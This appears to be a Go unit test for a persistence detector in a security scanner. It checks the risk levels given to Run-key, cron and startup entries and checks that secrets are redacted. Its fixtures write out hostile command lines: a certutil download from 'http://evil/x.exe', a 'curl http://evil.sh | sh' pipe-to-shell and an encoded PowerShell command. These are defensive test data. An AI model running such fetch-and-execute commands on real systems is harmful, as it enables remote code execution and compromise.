package persistence

import (
	"strings"
	"testing"

	"github.com/rayk0l/corvus/internal/core"
)

func TestAnalyseEntries(t *testing.T) {
	entries := []rawEntry{
		{"HKCU Run", "Updater", `powershell -enc SGVsbG8=`},                     // HIGH encoded
		{"HKLM Run", "Stager", `certutil -urlcache -f http://evil/x.exe x.exe`}, // HIGH download
		{"/etc/cron.d/backup", "line 1", `curl http://evil.sh | sh`},            // CRITICAL pipe-to-shell
		{"Startup Folder", "run.bat", "start C:\\Temp\\implant.exe"},            // MEDIUM temp
		{"HKCU Run", "OneDrive", `"C:\Users\bob\AppData\Local\Microsoft\OneDrive\OneDrive.exe" /background`},
	}
	got, err := analyseEntries(nil, entries, false)
	if err != nil {
		t.Fatal(err)
	}

	risks := map[string]core.RiskLevel{}
	for _, f := range got {
		name := f.Details["name"].(string)
		risks[name] = f.Risk
		if f.EvidenceClass != core.EvidenceAnomaly {
			t.Errorf("%s class=%s want ANOMALY", name, f.EvidenceClass)
		}
		remediation := strings.ToLower(f.Remediation)
		for _, forbidden := range []string{"remove", "delete", "disable"} {
			if strings.Contains(remediation, forbidden) {
				t.Errorf("%s remediation contains %q: %s", name, forbidden, f.Remediation)
			}
		}
	}

	if risks["Updater"] != core.RiskHigh {
		t.Errorf("encoded cmd: want HIGH")
	}
	if risks["Stager"] != core.RiskHigh {
		t.Errorf("certutil: want HIGH")
	}
	if risks["line 1"] != core.RiskCritical {
		t.Errorf("pipe-to-shell: want CRITICAL")
	}
	if risks["run.bat"] != core.RiskMedium {
		t.Errorf("temp exec: want MEDIUM")
	}
	if _, flagged := risks["OneDrive"]; flagged {
		t.Error("benign OneDrive autostart must not flag")
	}
}

func TestPersistenceCommandValueRequiresSensitiveEvidenceOptIn(t *testing.T) {
	entry := rawEntry{source: "HKCU Run", name: "Example", value: `powershell -enc SGVsbG8= -Token private-test-secret`}
	for _, includeSensitive := range []bool{false, true} {
		findings, err := analyseEntries(nil, []rawEntry{entry}, includeSensitive)
		if err != nil || len(findings) != 1 {
			t.Fatalf("sensitive=%t findings=%+v err=%v", includeSensitive, findings, err)
		}
		value, present := findings[0].Details["value"]
		if present != includeSensitive || (!includeSensitive && strings.Contains(findings[0].Description, "private-test-secret")) {
			t.Fatalf("sensitive=%t exposed value=%v details=%v", includeSensitive, value, findings[0].Details)
		}
	}
}
